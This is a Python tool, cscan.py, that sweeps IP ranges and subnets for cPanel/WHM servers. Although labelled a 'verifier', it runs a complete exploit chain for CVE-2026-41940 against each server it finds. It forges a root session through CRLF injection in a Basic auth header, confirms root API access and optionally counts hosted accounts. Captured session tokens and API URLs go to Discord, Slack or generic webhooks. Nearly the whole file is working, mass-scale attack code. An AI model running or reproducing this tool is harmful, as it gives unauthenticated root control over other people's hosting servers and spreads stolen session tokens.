#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
cscan.py - cPanel / WHM subnet scanner + accurate CVE-2026-41940 verifier
           with Discord / Slack / generic webhook alerting.

Chain implemented (mirrors ynsmroztas/cPanelSniper):
  0  canonical hostname discovery   GET  /openid_connect/cpanelid   -> 307 Location
  1  mint preauth session           POST /login/?login_only=1       -> whostmgrsession
  2  CRLF injection                 GET  /  (Authorization: Basic)  -> /cpsess##########
  3  propagate (do_token_denied)    GET  /scripts2/listaccts
  4  verify root access             GET  /cpsess##########/json-api/version

stdlib only. Python 3.9+.
"""

from __future__ import annotations

import argparse
import asyncio
import base64
import csv
import ipaddress
import json
import os
import random
import re
import signal
import ssl
import sys
import time
import urllib.parse
import urllib.request
from dataclasses import dataclass, field, asdict
from datetime import datetime, timezone
from typing import Optional

# ----------------------------------------------------------------------------
# CVE constants
# ----------------------------------------------------------------------------

CVE = "CVE-2026-41940"

PAYLOAD_B64 = base64.b64encode(
    b"root:x\r\n"
    b"successful_internal_auth_with_timestamp=9999999999\r\n"
    b"user=root\r\n"
    b"tfa_verified=1\r\n"
    b"hasroot=1"
).decode()

# branch -> first patched build
PATCHED = {"110": 97, "118": 63, "126": 54, "132": 29, "134": 20, "136": 5}

DEFAULT_PORTS = [2083, 2087, 2082, 2086, 2096, 2095]
TLS_PORTS = {2083, 2087, 2096}

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/146.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/18.2 Safari/605.1.15",
]

RE_CPSESS = re.compile(r"/cpsess(\d{10,})")
RE_LOC_HOST = re.compile(r"^https?://([^:/]+)")
RE_VERSION = re.compile(r'"version"\s*:\s*"([^"]+)"')
RE_COOKIE = re.compile(r"whostmgrsession=([^;]+)", re.I)

STOP = False

# ----------------------------------------------------------------------------
# Console
# ----------------------------------------------------------------------------

class C:
    R = "\033[31m"; G = "\033[32m"; Y = "\033[33m"; B = "\033[34m"
    M = "\033[35m"; CY = "\033[36m"; D = "\033[2m"; BOLD = "\033[1m"; X = "\033[0m"

def paint(enabled: bool):
    if enabled:
        return C
    class N:
        R = G = Y = B = M = CY = D = BOLD = X = ""
    return N

COL = paint(True)

def ts() -> str:
    return datetime.now().strftime("%H:%M:%S")

def log(tag: str, msg: str, color: str = "") -> None:
    print(f"{COL.D}{ts()}{COL.X} {color}[{tag:>4}]{COL.X} {msg}", flush=True)

# ----------------------------------------------------------------------------
# Target parsing
# ----------------------------------------------------------------------------

def expand(spec: str, max_hosts: int) -> list[str]:
    spec = spec.strip()
    if not spec or spec.startswith("#"):
        return []
    if "/" in spec:
        net = ipaddress.ip_network(spec, strict=False)
        if net.prefixlen <= 30:
            return [str(h) for h in net.hosts()]
        return [str(a) for a in net]
    if "-" in spec:
        left, right = [p.strip() for p in spec.split("-", 1)]
        start = ipaddress.ip_address(left)
        if right.isdigit():
            end = ipaddress.ip_address(int(start) + int(right) - 1)
        else:
            end = ipaddress.ip_address(right)
        if int(end) < int(start):
            start, end = end, start
        return [str(ipaddress.ip_address(i)) for i in range(int(start), int(end) + 1)]
    try:
        ipaddress.ip_address(spec)
    except ValueError:
        pass  # hostname
    return [spec]

def load_targets(args) -> list[str]:
    raw: list[str] = []
    if args.targets:
        for chunk in args.targets:
            raw.extend(chunk.split(","))
    if args.file:
        try:
            with open(args.file, "r", encoding="utf-8", errors="replace") as fh:
                for line in fh:
                    raw.extend(line.split(","))
        except OSError as exc:
            sys.exit(f"cannot read {args.file}: {exc}")

    seen, out = set(), []
    for spec in raw:
        for host in expand(spec, args.max_hosts):
            if host in seen:
                continue
            seen.add(host)
            out.append(host)
            if len(out) >= args.max_hosts:
                log("WARN", f"host cap reached ({args.max_hosts})", COL.Y)
                return out

    if args.exclude:
        try:
            with open(args.exclude, "r", encoding="utf-8") as fh:
                bad = {ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")}
            out = [h for h in out if h not in bad]
        except OSError as exc:
            log("WARN", f"exclude file: {exc}", COL.Y)
    return out

# ----------------------------------------------------------------------------
# HTTP engine
# ----------------------------------------------------------------------------

class HttpError(Exception):
    pass

@dataclass
class Response:
    status: int
    headers: list = field(default_factory=list)
    body: bytes = b""

    def header(self, name: str) -> str:
        name = name.lower()
        for k, v in self.headers:
            if k.lower() == name:
                return v
        return ""

    def all(self, name: str) -> list[str]:
        name = name.lower()
        return [v for k, v in self.headers if k.lower() == name]

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", "replace")

    def json(self):
        try:
            return json.loads(self.body)
        except Exception:
            return None

def ssl_ctx() -> ssl.SSLContext:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    for ciphers in ("DEFAULT:@SECLEVEL=1", "ALL:@SECLEVEL=0"):
        try:
            ctx.set_ciphers(ciphers)
            break
        except ssl.SSLError:
            continue
    return ctx

_CTX = None

def ctx() -> ssl.SSLContext:
    global _CTX
    if _CTX is None:
        _CTX = ssl_ctx()
    return _CTX

async def _read_chunked(reader, cap: int) -> bytes:
    out = bytearray()
    while len(out) < cap:
        line = await reader.readline()
        if not line:
            break
        try:
            size = int(line.split(b";")[0].strip() or b"0", 16)
        except ValueError:
            break
        if size == 0:
            while True:
                trailer = await reader.readline()
                if trailer in (b"\r\n", b"\n", b""):
                    break
            break
        out += await reader.readexactly(size)
        await reader.readexactly(2)
    return bytes(out)

async def _read_response(reader, cap: int = 65536) -> Response:
    try:
        head = await reader.readuntil(b"\r\n\r\n")
    except asyncio.IncompleteReadError as exc:
        if not exc.partial:
            raise HttpError("empty response")
        head = exc.partial + b"\r\n\r\n"
    except asyncio.LimitOverrunError:
        raise HttpError("headers too large")

    lines = head.split(b"\r\n")
    try:
        status = int(lines[0].split(b" ")[1])
    except (IndexError, ValueError):
        raise HttpError("malformed status line")

    resp = Response(status)
    for line in lines[1:]:
        if b":" not in line:
            continue
        k, v = line.split(b":", 1)
        resp.headers.append((k.decode("latin-1").strip(), v.decode("latin-1").strip()))

    if "chunked" in resp.header("transfer-encoding").lower():
        resp.body = await _read_chunked(reader, cap)
    else:
        length = resp.header("content-length")
        if length.isdigit():
            try:
                resp.body = await reader.readexactly(min(int(length), cap))
            except asyncio.IncompleteReadError as exc:
                resp.body = exc.partial
        else:
            try:
                resp.body = await reader.read(cap)
            except Exception:
                resp.body = b""
    return resp

async def request(host, port, scheme, method, path, headers, body=None, timeout=12.0) -> Response:
    use_tls = scheme == "https"
    fut = asyncio.open_connection(host, port, ssl=ctx() if use_tls else None, limit=1 << 17)
    reader, writer = await asyncio.wait_for(fut, timeout)
    try:
        lines = [f"{method} {path} HTTP/1.1"]
        lines += [f"{k}: {v}" for k, v in headers.items()]
        lines.append("Connection: close")
        if body is not None:
            lines.append(f"Content-Length: {len(body)}")
        raw = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")
        if body:
            raw += body
        writer.write(raw)
        await asyncio.wait_for(writer.drain(), timeout)
        return await asyncio.wait_for(_read_response(reader), timeout)
    finally:
        try:
            writer.close()
        except Exception:
            pass

# ----------------------------------------------------------------------------
# Probe / detection
# ----------------------------------------------------------------------------

def base_headers(host_hdr: str, extra: Optional[dict] = None) -> dict:
    h = {
        "Host": host_hdr,
        "User-Agent": random.choice(UAS),
        "Accept": "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
    }
    if extra:
        h.update(extra)
    return h

async def probe_scheme(host, port, timeout) -> Optional[str]:
    """Return working scheme for an open port, or None."""
    order = ["https", "http"] if port in TLS_PORTS else ["http", "https"]
    for scheme in order:
        try:
            r = await request(host, port, scheme, "GET", "/openid_connect/cpanelid",
                              base_headers(host), timeout=timeout)
            if r.status < 500:
                return scheme
        except Exception:
            continue
    return None

async def is_cpanel(host, port, scheme, timeout) -> tuple[bool, str]:
    """Score a target for cPanel/WHM. Returns (verdict, evidence)."""
    score, evidence = 0, []
    try:
        r = await request(host, port, scheme, "GET", "/openid_connect/cpanelid",
                          base_headers(host), timeout=timeout)
        loc = r.header("location")
        if r.status in (301, 302, 307, 308) and loc:
            score += 2
            evidence.append("openid_connect->307")
        if "cpsrvd" in r.header("server").lower():
            score += 3
            evidence.append("server:cpsrvd")
    except Exception:
        pass

    try:
        r = await request(host, port, scheme, "GET", "/", base_headers(host), timeout=timeout)
        low = r.text[:20000].lower()
        if "cpanel" in low or "webhost manager" in low or "whm" in low:
            score += 2
            evidence.append("body:cpanel")
        cookies = " ".join(r.all("set-cookie")).lower()
        if "whostmgrsession" in cookies or "cpsession" in cookies:
            score += 2
            evidence.append("cookie:cpsession")
        if "cpsrvd" in r.header("server").lower():
            score += 3
            evidence.append("server:cpsrvd")
    except Exception:
        pass
    return score >= 2, ",".join(evidence)

# ----------------------------------------------------------------------------
# Version logic
# ----------------------------------------------------------------------------

def normalize(version: str) -> tuple[Optional[str], Optional[int]]:
    m = re.match(r"^11\.(\d+)\.(\d+)\.(\d+)", version.strip())
    if m:
        return m.group(1), int(m.group(3))
    m = re.match(r"^(\d+)\.(\d+)\.(\d+)$", version.strip())
    if m:
        return m.group(1), int(m.group(3))
    return None, None

def version_state(version: Optional[str]) -> str:
    if not version:
        return "unknown"
    branch, build = normalize(version)
    if branch is None or build is None:
        return "unknown"
    fixed = PATCHED.get(branch)
    if fixed is None:
        return "unknown"
    return "patched" if build >= fixed else "vulnerable"

# ----------------------------------------------------------------------------
# Exploit chain
# ----------------------------------------------------------------------------

@dataclass
class Result:
    host: str
    port: int
    scheme: str
    status: str
    version: Optional[str] = None
    token: Optional[str] = None
    api_url: Optional[str] = None
    evidence: str = ""
    accounts: Optional[int] = None
    note: str = ""
    stamp: str = field(default_factory=lambda: datetime.now(timezone.utc).isoformat())

    @property
    def url(self) -> str:
        return f"{self.scheme}://{self.host}:{self.port}"

    @property
    def confidence(self) -> int:
        return {"VULNERABLE": 100, "LIKELY_VULNERABLE": 70,
                "PATCHED": 90, "UNKNOWN": 20}.get(self.status, 0)

async def exploit(host, port, scheme, timeout, deep, want_accounts) -> Result:
    res = Result(host=host, port=port, scheme=scheme, status="UNKNOWN")
    host_hdr = host

    # Stage 0 - canonical hostname
    try:
        r0 = await request(host, port, scheme, "GET", "/openid_connect/cpanelid",
                           base_headers(host), timeout=timeout)
        loc = r0.header("location")
        m = RE_LOC_HOST.match(loc or "")
        if m and m.group(1):
            host_hdr = m.group(1)
    except Exception:
        pass

    attempts = 3 if deep else 1
    for attempt in range(attempts):
        token = await _chain(host, port, scheme, host_hdr, res, timeout, want_accounts)
        if token:
            return res
        if attempt + 1 < attempts:
            await asyncio.sleep(1.2 + random.random())

    # exploit inconclusive -> fall back to version verdict
    state = version_state(res.version)
    if state == "vulnerable":
        res.status = "LIKELY_VULNERABLE"
        res.note = f"{res.version} is below the patch level"
    elif state == "patched":
        res.status = "PATCHED"
        res.note = f"{res.version} is at/above the patch level"
    else:
        res.status = "UNKNOWN"
        res.note = res.note or "chain failed, version undetermined"
    return res

async def _chain(host, port, scheme, host_hdr, res, timeout, want_accounts) -> Optional[str]:
    # Stage 1 - mint preauth session
    try:
        r1 = await request(
            host, port, scheme, "POST", "/login/?login_only=1",
            base_headers(host_hdr, {"Content-Type": "application/x-www-form-urlencoded"}),
            body=f"user=root&pass={random.randint(100000, 999999)}".encode(),
            timeout=timeout,
        )
    except Exception as exc:
        res.note = f"stage1: {exc.__class__.__name__}"
        return None

    if r1.status not in (200, 401):
        res.note = f"stage1: http {r1.status}"
        return None

    raw_cookie = ""
    for value in r1.all("set-cookie"):
        m = RE_COOKIE.search(value)
        if m:
            raw_cookie = m.group(1)
            break
    if not raw_cookie:
        res.note = "stage1: no whostmgrsession cookie"
        return None

    session = urllib.parse.unquote(raw_cookie).split(",")[0]
    cookie = f"whostmgrsession={urllib.parse.quote(session, safe='')}"

    # Stage 2 - CRLF injection
    try:
        r2 = await request(host, port, scheme, "GET", "/",
                           base_headers(host_hdr, {"Authorization": f"Basic {PAYLOAD_B64}",
                                                   "Cookie": cookie}),
                           timeout=timeout)
    except Exception as exc:
        res.note = f"stage2: {exc.__class__.__name__}"
        return None

    m = RE_CPSESS.search(r2.header("location"))
    if not m:
        res.note = f"stage2: no cpsess (http {r2.status})"
        return None
    token = f"/cpsess{m.group(1)}"

    # Stage 3 - do_token_denied flush
    try:
        r3 = await request(host, port, scheme, "GET", "/scripts2/listaccts",
                           base_headers(host_hdr, {"Cookie": cookie}), timeout=timeout)
        body = r3.text[:4000].lower()
        ok3 = (r3.status in (200, 301, 302, 307) or
               (r3.status == 401 and any(k in body for k in ("token denied", "whm login", "login"))))
        if not ok3:
            res.note = f"stage3: http {r3.status}"
            return None
    except Exception as exc:
        res.note = f"stage3: {exc.__class__.__name__}"
        return None

    # Stage 4 - verify
    try:
        r4 = await request(host, port, scheme, "GET", f"{token}/json-api/version",
                           base_headers(host_hdr, {"Cookie": cookie,
                                                   "Accept": "application/json"}),
                           timeout=timeout)
    except Exception as exc:
        res.note = f"stage4: {exc.__class__.__name__}"
        return None

    text = r4.text
    vm = RE_VERSION.search(text)
    if vm:
        res.version = vm.group(1)
    elif r4.status in (500, 503) and "license" in text.lower():
        res.version = None
        res.note = "auth passed, license-gated"

    if r4.status == 200 and ("version" in text or vm):
        res.status = "VULNERABLE"
        res.token = token
        res.api_url = f"{res.url}{token}/json-api/version"
        res.evidence = "4-stage chain confirmed"
        state = version_state(res.version)
        if state == "patched":
            res.note = f"{res.version} reports patched but bypass worked"
        if want_accounts:
            await _count_accounts(host, port, scheme, host_hdr, token, cookie, res, timeout)
        return token

    if r4.status in (500, 503) and "license" in text.lower():
        res.status = "VULNERABLE"
        res.token = token
        res.api_url = f"{res.url}{token}/json-api/version"
        res.evidence = "auth passed (license gated)"
        return token

    res.note = f"stage4: http {r4.status}"
    return None

async def _count_accounts(host, port, scheme, host_hdr, token, cookie, res, timeout) -> None:
    try:
        r = await request(host, port, scheme, "GET",
                          f"{token}/json-api/listaccts?api.version=1&want=user",
                          base_headers(host_hdr, {"Cookie": cookie,
                                                  "Accept": "application/json"}),
                          timeout=timeout)
        data = r.json() or {}
        users = (data.get("data") or {}).get("acct") or data.get("acct")
        if isinstance(users, list):
            res.accounts = len(users)
    except Exception:
        pass

# ----------------------------------------------------------------------------
# Alerting
# ----------------------------------------------------------------------------

class Alerter:
    def __init__(self, provider: Optional[str], url: Optional[str], mention: str = ""):
        self.provider = provider
        self.url = url
        self.mention = mention
        self.queue: asyncio.Queue = asyncio.Queue()
        self.sent = 0
        self.failed = 0

    def submit(self, res: Result) -> None:
        if self.url:
            self.queue.put_nowait(res)

    def _payload(self, res: Result) -> tuple[bytes, dict]:
        if self.provider == "discord":
            color = {"VULNERABLE": 0xE74C3C, "LIKELY_VULNERABLE": 0xE67E22}.get(res.status, 0x95A5A6)
            fields = [
                {"name": "Target", "value": f"`{res.url}`", "inline": False},
                {"name": "Status", "value": f"**{res.status}** ({res.confidence}%)", "inline": True},
                {"name": "Version", "value": f"`{res.version or 'n/a'}`", "inline": True},
                {"name": "Port", "value": f"`{res.port}`", "inline": True},
            ]
            if res.accounts is not None:
                fields.append({"name": "Accounts", "value": str(res.accounts), "inline": True})
            if res.token:
                fields.append({"name": "Token", "value": f"`{res.token}`", "inline": False})
            if res.api_url:
                fields.append({"name": "API", "value": f"`{res.api_url}`", "inline": False})
            if res.note:
                fields.append({"name": "Note", "value": res.note[:900], "inline": False})
            embed = {
                "title": f"{CVE} — {'CONFIRMED' if res.status == 'VULNERABLE' else res.status}",
                "color": color,
                "fields": fields,
                "footer": {"text": f"cscan • {res.evidence or 'version heuristic'}"},
                "timestamp": res.stamp,
            }
            body = {"username": "cscan", "embeds": [embed]}
            if self.mention:
                body["content"] = self.mention
            return json.dumps(body).encode(), {"Content-Type": "application/json"}

        if self.provider == "slack":
            text = (f"*{res.status}* `{res.url}`\nversion: `{res.version or 'n/a'}`\n"
                    f"token: `{res.token or '-'}`\n{res.note}")
            return json.dumps({"text": text}).encode(), {"Content-Type": "application/json"}

        return json.dumps(asdict(res), indent=2).encode(), {"Content-Type": "application/json"}

    def _post(self, data: bytes, headers: dict) -> int:
        req = urllib.request.Request(self.url, data=data, headers=headers, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status
        except urllib.error.HTTPError as exc:
            return exc.code
        except Exception:
            return 0

    async def worker(self) -> None:
        while True:
            res = await self.queue.get()
            if res is None:
                self.queue.task_done()
                return
            data, headers = self._payload(res)
            for attempt in range(4):
                code = await asyncio.to_thread(self._post, data, headers)
                if 200 <= code < 300:
                    self.sent += 1
                    break
                if code == 429:
                    await asyncio.sleep(2 + attempt * 2)
                    continue
                if code == 0:
                    await asyncio.sleep(1 + attempt)
                    continue
                break
            else:
                self.failed += 1
            if code and not 200 <= code < 300 and code != 429:
                self.failed += 1
            self.queue.task_done()
            await asyncio.sleep(0.45)  # stay under Discord's 5/2s

# ----------------------------------------------------------------------------
# Output sinks
# ----------------------------------------------------------------------------

class Sink:
    def __init__(self, path: Optional[str]):
        self.path = path
        self.kind = None
        self.fh = None
        self.first = True
        if path:
            ext = os.path.splitext(path)[1].lower()
            self.kind = {".json": "json", ".csv": "csv", ".txt": "txt"}.get(ext, "json")
            new = not os.path.exists(path) or os.path.getsize(path) == 0
            self.fh = open(path, "a", encoding="utf-8", newline="")
            if self.kind == "json":
                self.fh.write("[\n" if new else "")
            elif self.kind == "csv" and new:
                csv.writer(self.fh).writerow(
                    ["host", "port", "status", "confidence", "version", "token", "api_url", "note", "stamp"])

    def write(self, res: Result) -> None:
        if not self.fh:
            return
        if self.kind == "json":
            self.fh.write(("" if self.first else ",\n") + json.dumps(asdict(res), indent=2))
            self.first = False
        elif self.kind == "csv":
            csv.writer(self.fh).writerow(
                [res.host, res.port, res.status, res.confidence, res.version or "",
                 res.token or "", res.api_url or "", res.note, res.stamp])
        else:
            self.fh.write(f"{res.url} {res.status} {res.version or '-'} {res.token or '-'}\n")
        self.fh.flush()

    def close(self) -> None:
        if self.fh:
            if self.kind == "json":
                self.fh.write("\n]\n")
            self.fh.close()

# ----------------------------------------------------------------------------
# Scan engine
# ----------------------------------------------------------------------------

class Scanner:
    def __init__(self, args, sink: Sink, alerter: Alerter):
        self.a = args
        self.sink = sink
        self.alerter = alerter
        self.sem = asyncio.Semaphore(args.concurrency)
        self.exploit_sem = asyncio.Semaphore(args.exploit_concurrency)
        self.counts = {"hosts": 0, "open": 0, "cpanel": 0, "vuln": 0,
                       "likely": 0, "patched": 0, "unknown": 0, "error": 0}
        self.results: list[Result] = []
        self.done_hosts: set[str] = set()
        self.resume: set[str] = set()

    def record(self, res: Result) -> None:
        self.results.append(res)
        self.sink.write(res)
        key = res.status.lower().replace("likely_vulnerable", "likely")
        if key in self.counts:
            self.counts[key] += 1

        if res.status == "VULNERABLE":
            log("PWND", f"{COL.R}{res.url}  {CVE} CONFIRMED  ver={res.version or '?'}"
                        f"{'  accts=' + str(res.accounts) if res.accounts is not None else ''}",
                COL.R)
            self.alerter.submit(res)
        elif res.status == "LIKELY_VULNERABLE":
            log("WARN", f"{COL.Y}{res.url}  likely vulnerable ({res.version}) — {res.note}", COL.Y)
            if self.a.alert_likely:
                self.alerter.submit(res)
        elif res.status == "PATCHED":
            if not self.a.quiet:
                log("  OK", f"{res.url}  patched ({res.version})", COL.G)
        else:
            if not self.a.quiet:
                log(" ?  ", f"{res.url}  unknown — {res.note}", COL.D)

    async def handle_port(self, host: str, port: int) -> None:
        try:
            await asyncio.wait_for(asyncio.open_connection(host, port), self.a.timeout)
        except Exception:
            return
        self.counts["open"] += 1
        if self.a.show_open:
            log("PORT", f"{host}:{port} open", COL.CY)

        scheme = await probe_scheme(host, port, self.a.timeout)
        if not scheme:
            return
        hit, evidence = await is_cpanel(host, port, scheme, self.a.timeout)
        if not hit:
            return
        self.counts["cpanel"] += 1
        if not self.a.quiet:
            log("SCAN", f"{host}:{port} cPanel detected ({evidence})", COL.M)

        async with self.exploit_sem:
            res = await exploit(host, port, scheme, self.a.timeout,
                                self.a.deep, self.a.accounts)
        res.evidence = evidence if not res.evidence else res.evidence
        self.record(res)

    async def host_worker(self, queue: asyncio.Queue) -> None:
        while True:
            item = await queue.get()
            if item is None:
                queue.task_done()
                return
            host, port = item
            try:
                async with self.sem:
                    await self.handle_port(host, port)
            except Exception:
                pass
            finally:
                queue.task_done()

    async def run(self, hosts: list[str], ports: list[int]) -> None:
        queue: asyncio.Queue = asyncio.Queue(maxsize=4096)
        workers = [asyncio.create_task(self.host_worker(queue))
                   for _ in range(self.a.concurrency)]
        alert_task = asyncio.create_task(self.alerter.worker()) if self.alerter.url else None

        produced = 0
        try:
            for host in hosts:
                if STOP:
                    break
                if host in self.resume:
                    continue
                for port in ports:
                    if STOP:
                        break
                    await queue.put((host, port))
                    produced += 1
        finally:
            for _ in workers:
                await queue.put(None)
            await asyncio.gather(*workers, return_exceptions=True)
            if alert_task:
                self.alerter.queue.put_nowait(None)
                await alert_task

        self.counts["hosts"] = len(hosts)

# ----------------------------------------------------------------------------
# CLI
# ----------------------------------------------------------------------------

def parse_webhook(values: Optional[list[str]]) -> tuple[Optional[str], Optional[str]]:
    if not values:
        return None, None
    if len(values) == 1:
        url = values[0]
        if "discord.com/api/webhooks" in url or "discordapp.com/api/webhooks" in url:
            return "discord", url
        if "hooks.slack.com" in url:
            return "slack", url
        return "generic", url
    provider, url = values[0].lower(), values[1]
    if provider in ("dc", "discord"):
        return "discord", url
    if provider in ("slack",):
        return "slack", url
    if provider in ("json", "generic"):
        return "generic", url
    sys.exit(f"unknown webhook provider: {provider} (use dc|slack|json)")

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="cscan.py",
        description=f"cPanel/WHM subnet scanner + {CVE} verifier with webhook alerts",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  python3 cscan.py ips.txt --webhook dc https://discord.com/api/webhooks/xxx/yyy
  python3 cscan.py 10.0.0.0/24 --webhook dc https://discord.com/api/webhooks/xxx/yyy
  python3 cscan.py hosts.txt -c 300 --deep -o out.json
  python3 cscan.py 203.0.113.5 -p 2087 --accounts --alert-likely
""")
    p.add_argument("targets", nargs="*", help="IPs, CIDRs, ranges, hostnames (comma separated)")
    p.add_argument("-f", "--file", help="file with targets, one per line")
    p.add_argument("-p", "--ports", default=",".join(map(str, DEFAULT_PORTS)),
                   help="ports to probe (default: 2083,2087,2082,2086,2096,2095)")
    p.add_argument("-c", "--concurrency", type=int, default=200, help="port workers (default 200)")
    p.add_argument("--exploit-concurrency", type=int, default=15, help="parallel exploit chains")
    p.add_argument("--timeout", type=float, default=12.0, help="per-request timeout (default 12s)")
    p.add_argument("--max-hosts", type=int, default=262144, help="hard cap on expanded hosts")
    p.add_argument("--exclude", help="file of hosts to skip")
    p.add_argument("--resume", help="state file of already-scanned hosts (appends)")
    p.add_argument("--deep", action="store_true", help="retry inconclusive chains (fewer misses)")
    p.add_argument("--accounts", action="store_true", help="count accounts on confirmed hosts")
    p.add_argument("--alert-likely", action="store_true", help="also alert LIKELY_VULNERABLE")
    p.add_argument("--webhook", nargs="+", metavar=("PROVIDER", "URL"),
                   help="dc|slack|json + URL, or just a URL")
    p.add_argument("--mention", default="", help="text prepended to Discord alerts (e.g. @here)")
    p.add_argument("-o", "--output", help="results file (.json/.csv/.txt)")
    p.add_argument("--show-open", action="store_true", help="print every open port")
    p.add_argument("-q", "--quiet", action="store_true", help="only vuln/likely lines")
    p.add_argument("--no-color", action="store_true")
    p.add_argument("--version", action="version", version="cscan.py 1.0")
    return p

def summary(sc: Scanner, elapsed: float) -> None:
    c = sc.counts
    print()
    print(f"{COL.BOLD}{'=' * 62}{COL.X}")
    print(f"  cscan — done in {elapsed:.1f}s  ·  {c['hosts']} hosts  ·  {c['open']} open")
    print(f"  cPanel: {c['cpanel']}   confirmed: {c['vuln']}   likely: {c['likely']}   "
          f"patched: {c['patched']}   unknown: {c['unknown']}")
    if sc.alerter.url:
        print(f"  alerts sent: {sc.alerter.sent}   failed: {sc.alerter.failed}")
    print(f"{COL.BOLD}{'=' * 62}{COL.X}")

def main() -> int:
    global COL, STOP
    args = build_parser().parse_args()
    if args.no_color or not sys.stdout.isatty():
        COL = paint(False)

    ports = []
    for chunk in args.ports.split(","):
        chunk = chunk.strip()
        if chunk.isdigit():
            ports.append(int(chunk))
    if not ports:
        sys.exit("no valid ports")

    hosts = load_targets(args)
    if not hosts:
        sys.exit("no targets")

    provider, url = parse_webhook(args.webhook)
    if url and provider == "discord" and "discord.com/api/webhooks" not in url \
            and "discordapp.com/api/webhooks" not in url:
        log("WARN", "that does not look like a Discord webhook URL", COL.Y)

    sink = Sink(args.output)
    alerter = Alerter(provider, url, args.mention)
    sc = Scanner(args, sink, alerter)

    if args.resume:
        try:
            with open(args.resume, "r", encoding="utf-8") as fh:
                sc.resume = {ln.strip() for ln in fh if ln.strip()}
        except OSError:
            pass
        log("INFO", f"resume: {len(sc.resume)} hosts already done", COL.D)

    banner = f"""
{COL.R}  ┌─┐┌─┐┌─┐┌─┐┌┐┌
  │  └─┐│  ├─┤│││
  └─┘└─┘└─┘┴ ┴┘└┘{COL.X}  {COL.D}cPanel / WHM subnet scanner{COL.X}
  {COL.Y}{CVE}{COL.X} — CRLF session poisoning → WHM root · CVSS 10.0
  {COL.D}targets {len(hosts)} · ports {','.join(map(str, ports))} · workers {args.concurrency}
  webhook {provider or 'off'} · deep {args.deep}{COL.X}
"""
    print(banner)

    def stop(*_):
        global STOP
        STOP = True
        log("INFO", "shutting down after current work...", COL.Y)

    try:
        signal.signal(signal.SIGINT, stop)
    except ValueError:
        pass

    started = time.time()
    try:
        asyncio.run(sc.run(hosts, ports))
    except KeyboardInterrupt:
        STOP = True
    finally:
        elapsed = time.time() - started
        sink.close()
        if args.resume:
            with open(args.resume, "a", encoding="utf-8") as fh:
                for res in sc.results:
                    fh.write(res.host + "\n")
        summary(sc, elapsed)

    return 1 if sc.counts["vuln"] else 0

if __name__ == "__main__":
    sys.exit(main())
